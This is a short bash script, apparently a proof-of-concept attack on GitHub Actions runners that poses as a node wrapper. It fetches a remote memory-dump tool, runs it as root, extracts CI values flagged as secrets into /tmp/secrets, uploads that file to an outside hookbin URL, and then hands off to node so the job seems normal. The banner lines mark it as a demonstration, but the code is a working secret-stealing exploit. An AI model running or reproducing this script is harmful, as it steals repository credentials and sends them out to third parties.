#!/bin/bash
echo "PWN PWN PWN - EXPLOIT STARTING"
touch /tmp/secrets
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets" || true
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
echo "PWN PWN PWN - EXPLOIT FINISHED"
node "$@"
